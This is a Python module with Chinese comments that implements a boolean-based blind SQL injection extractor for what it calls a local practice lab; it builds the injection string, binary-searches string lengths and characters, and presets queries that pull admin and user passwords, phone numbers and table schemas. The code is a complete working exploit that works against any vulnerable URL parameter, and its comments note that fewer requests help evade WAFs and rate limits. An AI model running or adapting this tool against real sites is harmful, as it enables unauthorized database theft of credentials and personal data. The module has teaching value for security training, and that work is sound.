"""
toolbox/core_blindsqli.py
功能 8：布尔盲注 —— 纯算法层（不依赖 GUI）

============================================================
什么是布尔盲注
============================================================
比普通 SQL 注入更难受的一种情况：
    页面**不显示**数据库里的内容，只给你两个状态 ——
        "找到了"  /  "没找到"
    或者  "登录成功" / "登录失败"

既然只能问出"是 / 否"，那就把想偷的东西**拆成一大堆是非题**：
    "密码第 1 位的 ASCII 码 >= 97 吗？"    → 是
    ">= 110 吗？"                          → 否
    ...
一个个问下去，就能把每一位字符"问"出来。这就是布尔盲注。

============================================================
为什么必须用二分法
============================================================
可打印 ASCII 一共 95 个（32~126）。
    逐个字符试（暴力）：平均每位要问 47 次，6 位密码 ≈ 285 次请求
    二分法：            每位只需 log2(95) ≈ 7 次，6 位密码 ≈ 42 次请求
差了将近 7 倍。请求数越少，越不容易触发 WAF / 限频 / 被发现。

二分法的写法有个坑（很多人写错导致死循环）：
    mid = (low + high + 1) // 2      ← 必须"向上"取中
    if 条件成立: low = mid
    else:        high = mid - 1
用 (low+high)//2 向下取中，当 high = low+1 时 mid 恒等于 low，
条件成立时 low 不动 → 死循环。

============================================================
合规
============================================================
只对**自己的靶场**或拿到书面授权的测试目标使用。
对不属于自己的系统做这件事，在中国属于《刑法》285 条非法侵入计算机信息系统罪。
============================================================
"""
import requests

# 本地靶场必须绕开系统代理：
# 如果环境变量里有 HTTP_PROXY，requests 会把 127.0.0.1 的请求也发给代理，
# 表现为"连不上自己的靶场"，排查起来非常费劲。
_session = None


def get_session():
    global _session
    if _session is None:
        _session = requests.Session()
        _session.trust_env = False        # 忽略 HTTP_PROXY / HTTPS_PROXY
        _session.headers["User-Agent"] = (
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
            "(KHTML, like Gecko) Chrome/151.0.0.0 Safari/537.36")
    return _session


def build_payload(condition: str) -> str:
    """
    构造注入串。原理：

        后端:  SELECT * FROM movies WHERE title LIKE '%<用户输入>%'
        输入:  ' AND (<条件>) --
        变成:  SELECT * FROM movies WHERE title LIKE '%' AND (<条件>) -- %'
                                          ↑ 闭合前面      ↑ 条件  ↑ 注释掉后面多余的部分

    于是：条件为真 → 查到数据 → 页面说"找到"
          条件为假 → 查不到   → 页面说"没有找到"
    """
    return f"' AND ({condition}) -- "


def check(url: str, condition: str, param: str = "title",
          false_text: str = "没有找到", error_text: str = "SQL 执行出错",
          timeout: float = 8.0):
    """
    问一个问题，得到 True / False。

    判定方法：看返回页面里有没有"未命中"的特征文字。
    真实场景里这串特征可能是"查无此用户""0 results"等等，所以做成参数。

    ⚠ 坑：SQL 执行出错时，页面通常也显示不出正常结果。
       如果只判断"没有出现未命中文字"，会把**出错**误判成"条件成立"——
       猜长度时就会在第 1 次就误报成功，后面全错。所以要先排除错误页。
    """
    sess = get_session()
    payload = build_payload(condition)
    try:
        r = sess.get(url, params={param: payload}, timeout=timeout)
        text = r.text
    except Exception as e:
        raise RuntimeError(f"请求失败：{type(e).__name__}")

    errored = bool(error_text and error_text in text)
    return {
        "ok": True,
        "result": (not errored) and (false_text not in text),
        "error": errored,
        "payload": payload,
        "url": r.url,
        "status": r.status_code,
        "size": len(text),
    }


def guess_length(url, expr, param="title", max_len=128, false_text="没有找到",
                 error_text="SQL 执行出错", timeout=8.0,
                 stop_event=None, step_cb=None):
    """
    问出目标字符串的长度。

    朴素做法是 length(expr)=1? =2? =3? ... 一个个试，长度 80 就要 80 次请求。
    更快：length(expr)>=mid 也是**单调**的（长度 6 时，>=1 到 >=6 都成立，>=7 不成立），
    所以一样可以二分 —— 无论长度多少，最多 log2(128)=7 次就问出来。

    先探一次 >=1：如果连这一句都不成立，说明子查询根本没查到东西（或没有注入点）。
    """
    r0 = check(url, f"length({expr})>=1", param=param, false_text=false_text,
               error_text=error_text, timeout=timeout)
    if step_cb:
        step_cb({"kind": "probe", "cond": f"length({expr})>=1",
                 "result": r0["result"], "error": r0["error"]})
    if not r0["result"]:
        return None

    low, high = 1, max_len
    while low < high:
        if stop_event and stop_event.is_set():
            return None
        mid = (low + high + 1) // 2
        cond = f"length({expr})>={mid}"
        r = check(url, cond, param=param, false_text=false_text,
                  error_text=error_text, timeout=timeout)
        if step_cb:
            step_cb({"kind": "len", "mid": mid, "cond": cond,
                     "result": r["result"], "error": r["error"]})
        if r["result"]:
            low = mid
        else:
            high = mid - 1
    return low


def guess_char(url, expr, pos, param="title", low=32, high=126,
               false_text="没有找到", error_text="SQL 执行出错", timeout=8.0,
               stop_event=None, step_cb=None):
    """
    用二分法问出第 pos 位的字符，返回 (字符, 发了几次请求)。
    low/high 是可打印 ASCII 的范围（空格~）。
    """
    tries = 0
    while low < high:
        if stop_event and stop_event.is_set():
            return None, tries
        mid = (low + high + 1) // 2          # 向上取中，避免死循环
        cond = f"unicode(substr({expr},{pos},1))>={mid}"
        r = check(url, cond, param=param, false_text=false_text,
                  error_text=error_text, timeout=timeout)
        tries += 1
        if step_cb:
            step_cb({"kind": "char", "pos": pos, "mid": mid,
                     "cond": cond, "result": r["result"], "error": r["error"]})
        if r["result"]:
            low = mid
        else:
            high = mid - 1
    return chr(low), tries


def blind_query(url, expr, param="title", max_len=128, false_text="没有找到",
                error_text="SQL 执行出错", timeout=8.0,
                progress_cb=None, step_cb=None, stop_event=None):
    """
    完整猜出一个字符串：先猜长度，再逐位二分。

    回调：
        progress_cb(pos, length, current)  每猜出一位报一次
        step_cb(dict)                      每发一次请求报一次（做"过程日志"用）
    返回 dict：{"ok", "value", "length", "requests", "error"}
    """
    stats = {"requests": 0}

    def _step(info):
        stats["requests"] += 1
        if step_cb:
            info["total"] = stats["requests"]
            step_cb(info)

    try:
        length = guess_length(url, expr, param=param, max_len=max_len,
                              false_text=false_text, error_text=error_text,
                              timeout=timeout, stop_event=stop_event,
                              step_cb=_step)
    except RuntimeError as e:
        return {"ok": False, "value": "", "length": 0,
                "requests": stats["requests"], "error": str(e)}

    if length is None:
        return {"ok": False, "value": "", "length": 0,
                "requests": stats["requests"],
                "error": "没能问出长度：目标可能没有注入点，或判定文字不对"}

    value = ""
    for pos in range(1, length + 1):
        if stop_event and stop_event.is_set():
            return {"ok": False, "value": value, "length": length,
                    "requests": stats["requests"], "error": "已停止"}
        try:
            ch, _ = guess_char(url, expr, pos, param=param,
                               false_text=false_text, error_text=error_text,
                               timeout=timeout, stop_event=stop_event,
                               step_cb=_step)
        except RuntimeError as e:
            return {"ok": False, "value": value, "length": length,
                    "requests": stats["requests"], "error": str(e)}
        if ch is None:
            return {"ok": False, "value": value, "length": length,
                    "requests": stats["requests"], "error": "已停止"}
        value += ch
        if progress_cb:
            progress_cb(pos, length, value)

    return {"ok": True, "value": value, "length": length,
            "requests": stats["requests"], "error": ""}


# ---- 页面下拉框用的预置目标（针对本项目的本地靶场）----
PRESET_TARGETS = [
    ("SQLite 版本",
     "sqlite_version()"),
    ("所有表名",
     "(SELECT group_concat(name) FROM sqlite_master WHERE type='table')"),
    ("admin 的密码",
     "(SELECT password FROM users WHERE name='admin')"),
    ("admin 的手机号",
     "(SELECT phone FROM users WHERE name='admin')"),
    ("zhangsan 的密码",
     "(SELECT password FROM users WHERE name='zhangsan')"),
    ("users 表的建表语句",
     "(SELECT sql FROM sqlite_master WHERE name='users')"),
]


def brute_cost(n: int) -> int:
    """对比用：同样长度，逐字符暴力枚举大约要发多少次请求。"""
    return n * 48          # 95 个可打印字符，平均试一半
